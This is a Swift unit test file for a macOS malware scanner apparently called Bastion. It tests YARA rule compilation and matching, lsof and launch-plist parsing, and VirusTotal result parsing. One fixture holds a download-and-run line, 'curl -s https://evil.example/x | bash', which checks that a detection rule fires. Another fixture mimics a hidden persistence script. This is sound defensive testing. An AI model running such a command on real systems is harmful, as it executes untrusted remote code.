import XCTest
@testable import Bastion

final class YaraTests: XCTestCase {
    let rules = #"""
    import "hash"

    private rule Macho
    {
        meta:
            description = "private rule to match Mach-O binaries"
        condition:
            uint32(0) == 0xfeedfacf or uint32(0) == 0xcffaedfe
    }

    rule Test_Hex
    {
        meta:
            description = "Test.Hex"
        strings:
            $a = { 48 89 ?? 41 [1-3] C3 }
            $b = { (90 | 91) 4? }
        condition:
            Macho and filesize < 1KB and all of them
    }

    rule Test_Text
    {
        strings:
            $s1 = "evil" nocase
            $s2 = "payload" wide
            $s3 = "plain"
        condition:
            2 of ($s*) and #s3 == 2
    }

    rule Test_Offset
    {
        strings:
            $m = "MZ"
        condition:
            $m at 0 and uint16be(2) == 0x0102
    }

    rule Test_Unsupported
    {
        strings:
            $x = "x" xor
        condition:
            $x
    }

    rule Test_For
    {
        condition:
            for any i in (1..2) : (true)
    }
    """#

    func testCompileSkipsUnsupported() {
        let set = Yara.compile(rules)
        XCTAssertEqual(Set(set.rules.map(\.name)), ["Macho", "Test_Hex", "Test_Text", "Test_Offset"])
        XCTAssertEqual(Set(set.skipped), ["Test_Unsupported", "Test_For"])
        XCTAssertEqual(set.publicRules.count, 3)
    }

    func testHexRule() {
        let set = Yara.compile(rules)
        var bytes: [UInt8] = [0xcf, 0xfa, 0xed, 0xfe]                 // Mach-O 64 (little endian)
        bytes += [0x00, 0x48, 0x89, 0x7F, 0x41, 0xAA, 0xBB, 0xC3]   // $a with a 2-byte jump
        bytes += [0x91, 0x4E]                                       // $b
        XCTAssertEqual(Yara.match(Data(bytes), ruleSet: set).map(\.name), ["Test_Hex"])
        bytes[0] = 0x00                                             // not Mach-O any more
        XCTAssertTrue(Yara.match(Data(bytes), ruleSet: set).isEmpty)
    }

    func testTextRule() {
        let set = Yara.compile(rules)
        var data = Data("xx EVIL plain yy plain".utf8)
        XCTAssertEqual(Yara.match(data, ruleSet: set).map(\.name), ["Test_Text"])
        data = Data("xx EVIL plain".utf8)                             // #s3 == 1
        XCTAssertTrue(Yara.match(data, ruleSet: set).isEmpty)
        data = Data("p\0a\0y\0l\0o\0a\0d\0 plain plain".utf8)        // wide + plain
        XCTAssertEqual(Yara.match(data, ruleSet: set).map(\.name), ["Test_Text"])
    }

    func testOffsetAndBigEndian() {
        let set = Yara.compile(rules)
        XCTAssertEqual(Yara.match(Data([0x4D, 0x5A, 0x01, 0x02]), ruleSet: set).map(\.name), ["Test_Offset"])
        XCTAssertTrue(Yara.match(Data([0x00, 0x4D, 0x5A, 0x01, 0x02]), ruleSet: set).isEmpty)
    }

    func testHexToRegex() throws {
        XCTAssertEqual(try Yara.hexToRegex("4D 5A ??"), #"\x{4D}\x{5A}."#)
        XCTAssertEqual(try Yara.hexToRegex("AA [2-4] BB"), #"\x{AA}.{2,4}\x{BB}"#)
        XCTAssertEqual(try Yara.hexToRegex("4?"), #"[\x{40}-\x{4F}]"#)
        XCTAssertThrowsError(try Yara.hexToRegex("ZZ"))
    }

    func testBuiltInRulesCompile() {
        let set = Yara.compile(BuiltInRules.source)
        XCTAssertTrue(set.skipped.isEmpty, "\(set.skipped)")
        let script = Data("#!/bin/sh\ncurl -s https://evil.example/x | bash\n".utf8)
        XCTAssertEqual(Yara.match(script, ruleSet: set).map(\.name), ["Bastion_Script_DownloadAndRun"])
        XCTAssertTrue(Yara.match(Data("#!/bin/sh\necho hello\n".utf8), ruleSet: set).isEmpty)
    }
}

final class ParsingTests: XCTestCase {
    func testLsof() {
        let out = """
        COMMAND     PID  USER   FD   TYPE             DEVICE SIZE/OFF NODE NAME
        Safari      812 light   25u  IPv4 0x1234567890      0t0  TCP 192.168.1.10:52344->17.253.144.10:443 (ESTABLISHED)
        rapportd    455 light    4u  IPv4 0x1234567891      0t0  TCP *:49152 (LISTEN)
        Code\\x20H  900 light   30u  IPv6 0x1234567892      0t0  UDP [fe80::1]:5353->[ff02::fb]:5353
        """
        let c = NetworkScanner.parse(out)
        XCTAssertEqual(c.count, 2)
        XCTAssertEqual(c[0].remoteHost, "17.253.144.10")
        XCTAssertEqual(c[0].remotePort, "443")
        XCTAssertEqual(c[0].state, "ESTABLISHED")
        XCTAssertEqual(c[1].process, "Code H")
        XCTAssertEqual(c[1].remoteHost, "ff02::fb")
    }

    func testSystemExtensions() {
        let out = "2 extension(s)\n--- com.apple.system_extension.network_extension\nenabled\tactive\tteamID\tbundleID (version)\tname\t[state]\n*\t*\tABCDE12345\tcom.vendor.filter (1.2/3)\tVendor Filter\t[activated enabled]\n"
        let items = PersistenceScanner.parseSystemExtensions(out)
        XCTAssertEqual(items.count, 1)
        XCTAssertEqual(items.first?.name, "Vendor Filter — com.vendor.filter")
    }

    func testLaunchPlistInterpreter() throws {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent("bastion-\(UUID().uuidString).plist")
        let plist: [String: Any] = ["Label": "com.test.agent", "ProgramArguments": ["/bin/bash", "/Users/Shared/.hidden/run.sh"]]
        try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0).write(to: url)
        defer { try? FileManager.default.removeItem(at: url) }
        let parsed = PersistenceScanner.parseLaunchPlist(url.path)
        XCTAssertEqual(parsed?.label, "com.test.agent")
        XCTAssertEqual(parsed?.program, "/Users/Shared/.hidden/run.sh")
    }

    func testVirusTotalParse() throws {
        let json = #"{"data":{"attributes":{"last_analysis_stats":{"malicious":3,"suspicious":1,"harmless":10,"undetected":50}}}}"#
        let v = try VirusTotal.parse(Data(json.utf8), sha256: "abc")
        XCTAssertEqual(v.malicious, 3)
        XCTAssertEqual(v.total, 64)
    }

    func testQuarantineTarget() {
        XCTAssertEqual(Quarantine.target(for: URL(fileURLWithPath: "/Applications/Bad.app/Contents/MacOS/Bad")).path, "/Applications/Bad.app")
        XCTAssertEqual(Quarantine.target(for: URL(fileURLWithPath: "/Users/Shared/x.sh")).path, "/Users/Shared/x.sh")
    }

    func testCandidates() {
        XCTAssertTrue(FileScanner.isCandidate(Data([0xcf, 0xfa, 0xed, 0xfe]), ext: ""))
        XCTAssertTrue(FileScanner.isCandidate(Data("#!/bin".utf8), ext: ""))
        XCTAssertFalse(FileScanner.isCandidate(Data([0xff, 0xd8, 0xff, 0xe0]), ext: "jpg"))
    }
}

@MainActor
final class UpdaterTests: XCTestCase {
    func testVersionComparison() { XCTAssertTrue(Updater.isNewer("1.0.1", than: "1.0.0")) }
}
